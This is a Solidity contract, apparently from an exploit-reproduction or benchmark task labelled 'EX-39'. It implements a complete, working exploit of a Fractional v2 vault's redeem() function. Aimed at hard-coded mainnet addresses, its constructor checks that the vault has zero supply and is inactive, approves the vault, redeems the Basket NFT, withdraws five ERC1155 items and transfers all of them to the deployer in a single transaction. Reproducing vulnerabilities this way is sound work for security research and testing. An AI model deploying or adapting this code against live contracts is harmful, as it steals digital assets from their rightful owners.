// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

/// @title FractionalRedeemer
/// @notice Single-transaction executor for EX-39: exploits Fractional v2 Vault.redeem()
///         on a zero-supply inactive vault and forwards the Basket NFT + its five
///         ERC1155 items to the deployer (msg.sender) in one atomic deployment tx.
/// @dev No owner, no stored funds, no external calls after construction. Aborts
///      atomically if any preflight invariant is not met.

interface IFERC1155Like {
    function setApprovalForAll(address operator, bool approved) external;
    function totalSupply(uint256 id) external view returns (uint256);
}

interface IVaultLike {
    function auctionState() external view returns (uint8);
    function token() external view returns (address);
    function id() external view returns (uint256);
    function fractions() external view returns (address);
    function fractionsID() external view returns (uint256);
    function winning() external view returns (address);
    function redeem() external;
}

interface IBasketLike {
    function ownerOf(uint256 tokenId) external view returns (address);
    function withdrawERC1155(address token, uint256 tokenId, uint256 amount) external;
}

interface IERC721Like {
    function transferFrom(address from, address to, uint256 tokenId) external;
    function ownerOf(uint256 tokenId) external view returns (address);
}

interface IERC1155Like {
    function balanceOf(address account, uint256 id) external view returns (uint256);
    function safeBatchTransferFrom(
        address from,
        address to,
        uint256[] calldata ids,
        uint256[] calldata amounts,
        bytes calldata data
    ) external;
}

contract FractionalRedeemer {
    address public constant FERC = 0xb2469a7dd9E154c97b99b33E88196f7024F2979e;
    address public constant VAULT = 0xC20DeE172C6f08EA552558f7D6DEbc1732b858Be;
    address public constant BASKET = 0x3A6BDFded31a3988cD89Dd46C48333Aae2B188b0;
    address public constant OS_STOREFRONT = 0x495f947276749Ce646f68AC8c248420045cb7b5e;

    constructor() {
        // Exact preflight invariants at pinned block 26682390 (and checked live at run time).
        require(IVaultLike(VAULT).auctionState() == 0, "EX39: vault not inactive");
        require(IVaultLike(VAULT).fractions() == FERC, "EX39: fractions mismatch");
        require(IVaultLike(VAULT).fractionsID() == 28, "EX39: fractionsID mismatch");
        require(IVaultLike(VAULT).token() == BASKET, "EX39: token mismatch");
        require(IVaultLike(VAULT).id() == 0, "EX39: underlying id mismatch");
        require(IVaultLike(VAULT).winning() == address(0), "EX39: already redeemed/winner set");
        require(IFERC1155Like(FERC).totalSupply(28) == 0, "EX39: supply not zero");
        require(IBasketLike(BASKET).ownerOf(0) == VAULT, "EX39: basket not owned by vault");

        uint256[] memory ids = new uint256[](5);
        ids[0] = 22591671881073184979188980425269911072676308641140636301202818598613393866753; // Episode_01
        ids[1] = 22591671881073184979188980425269911072676308641140636301202818599712905494529; // Episode_02
        ids[2] = 22591671881073184979188980425269911072676308641140636301202818600812417122305; // Episode_3
        ids[3] = 22591671881073184979188980425269911072676308641140636301202818601911928750081; // Episode_04
        ids[4] = 22591671881073184979188980425269911072676308641140636301202818603011440377857; // Episode_05
        for (uint256 i; i < 5; ++i) {
            require(IERC1155Like(OS_STOREFRONT).balanceOf(BASKET, ids[i]) == 1, "EX39: item missing");
        }

        // 1. Attacker (this contract) approves VAULT as ERC1155 operator, satisfying FERC1155.burn's check.
        IFERC1155Like(FERC).setApprovalForAll(VAULT, true);
        // 2. redeem(): auctionState == inactive passes; burn(this, 28, totalSupply(28)=0) succeeds;
        //    Basket token 0 is transferred from VAULT to this contract; state -> redeemed; winning -> this.
        IVaultLike(VAULT).redeem();
        require(IBasketLike(BASKET).ownerOf(0) == address(this), "EX39: redeem failed");

        // 3. Withdraw all five ERC1155 items from Basket (caller is owner of Basket token 0).
        uint256[] memory amounts = new uint256[](5);
        for (uint256 i; i < 5; ++i) {
            IBasketLike(BASKET).withdrawERC1155(OS_STOREFRONT, ids[i], 1);
            require(IERC1155Like(OS_STOREFRONT).balanceOf(address(this), ids[i]) == 1, "EX39: withdraw failed");
            amounts[i] = 1;
        }

        // 4. Forward Basket ERC721 and all five ERC1155s to deployer EOA (msg.sender).
        address recipient = msg.sender;
        IERC721Like(BASKET).transferFrom(address(this), recipient, 0);
        IERC1155Like(OS_STOREFRONT).safeBatchTransferFrom(address(this), recipient, ids, amounts, "");
        require(IBasketLike(BASKET).ownerOf(0) == recipient, "EX39: basket forward failed");
        for (uint256 i; i < 5; ++i) {
            require(IERC1155Like(OS_STOREFRONT).balanceOf(recipient, ids[i]) == 1, "EX39: item forward failed");
        }
    }

    function onERC1155Received(address, address, uint256, uint256, bytes calldata) external pure returns (bytes4) {
        return this.onERC1155Received.selector;
    }

    function onERC1155BatchReceived(address, address, uint256[] calldata, uint256[] calldata, bytes calldata) external pure returns (bytes4) {
        return this.onERC1155BatchReceived.selector;
    }

    function onERC721Received(address, address, uint256, bytes calldata) external pure returns (bytes4) {
        return this.onERC721Received.selector;
    }

    receive() external payable {}
}
